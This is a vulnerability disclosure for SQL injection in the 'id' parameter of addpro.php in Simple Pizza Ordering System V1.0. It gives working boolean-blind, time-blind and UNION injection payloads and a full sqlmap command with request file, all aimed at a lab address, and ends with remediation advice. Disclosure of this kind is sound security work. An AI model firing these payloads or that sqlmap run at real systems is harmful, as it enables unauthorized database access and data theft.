# Simple Pizza Ordering System V1.0 addpro.php SQL injection

# NAME OF AFFECTED PRODUCT(S)

- Simple Pizza Ordering System

## Vendor Homepage

- [ Simple Pizza Ordering System In PHP With Source Code](https://code-projects.org/simple-pizza-ordering-system-in-php-with-source-code/)

# AFFECTED AND/OR FIXED VERSION(S)

## submitter

- ZouLimin

## VERSION(S)

- V1.0

## Software Link

- [ Simple Pizza Ordering System In PHP With Source Code](https://code-projects.org/simple-pizza-ordering-system-in-php-with-source-code/)

# PROBLEM TYPE

## Vulnerability Type

- SQL injection

## Root Cause

- A SQL injection vulnerability was found in the 'addpro.php' file of the 'Simple Pizza Ordering System' project. The reason for this issue is that attackers inject malicious code from the parameter "id" and use it directly in SQL queries without the need for appropriate cleaning or validation. This allows attackers to forge input values, thereby manipulating SQL queries and performing unauthorized operations.

## Impact

- Attackers can exploit this SQL injection vulnerability to achieve unauthorized database access, sensitive data leakage, data tampering, comprehensive system control, and even service interruption, posing a serious threat to system security and business continuity.

# DESCRIPTION

- During the security review of "Simple Pizza Ordering System", discovered a critical SQL injection vulnerability in the "addpro.php" file. This vulnerability stems from insufficient user input validation of the 'id' parameter, allowing attackers to inject malicious SQL queries. Therefore, attackers can gain unauthorized access to databases, modify or delete data, and access sensitive information. Immediate remedial measures are needed to ensure system security and protect data integrity.

# No login or authorization is required to exploit this vulnerability

# Vulnerability details and POC

## Vulnerability type:

- boolean-based blind
- time-based blind
- UNION query

## Vulnerability location:

- 'id' parameter

## Payload:

---
Parameter: #1* (URI)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: http://192.168.43.168:80/addpro.php?id=1 AND 6783=6783
    Vector: AND [INFERENCE]

    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind
    Payload: http://192.168.43.168:80/addpro.php?id=1 AND SLEEP(5)
    Vector: AND [RANDNUM]=IF(([INFERENCE]),SLEEP([SLEEPTIME]),[RANDNUM])

    Type: UNION query
    Title: Generic UNION query (NULL) - 5 columns
    Payload: http://192.168.43.168:80/addpro.php?id=1 UNION ALL SELECT NULL,NULL,CONCAT(0x71786b7671,0x5a707256464b6f4f437061545843556e435757685a454f745874794152786b70707a7971744a506b,0x7176706b71),NULL,NULL-- QXYc
    Vector:  UNION ALL SELECT NULL,NULL,[QUERY],NULL,NULL[GENERIC_SQL_COMMENT]
---

![image-20251109174024101](assets/image-20251109174024101.png)

## The following are screenshots of some specific information obtained from testing and running with the sqlmap tool:

```
python sqlmap.py -r data.txt --dbs -v 3 --batch --level 5
//data.txt
GET /addpro.php?id=1* HTTP/1.1
Host: 192.168.43.168:80
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.9
Cookie: 
Connection: keep-alive
```

# Attack results

![image-20251109174047301](assets/image-20251109174047301.png)

# Suggested repair



1. **Use prepared statements and parameter binding:** Preparing statements can prevent SQL injection as they separate SQL code from user input data. When using prepare statements, the value entered by the user is treated as pure data and will not be interpreted as SQL code.
2. **Input validation and filtering:** Strictly validate and filter user input data to ensure it conforms to the expected format.
3. **Minimize database user permissions:** Ensure that the account used to connect to the database has the minimum necessary permissions. Avoid using accounts with advanced permissions (such as' root 'or' admin ') for daily operations.
4. **Regular security audits:** Regularly conduct code and system security audits to promptly identify and fix potential security vulnerabilities.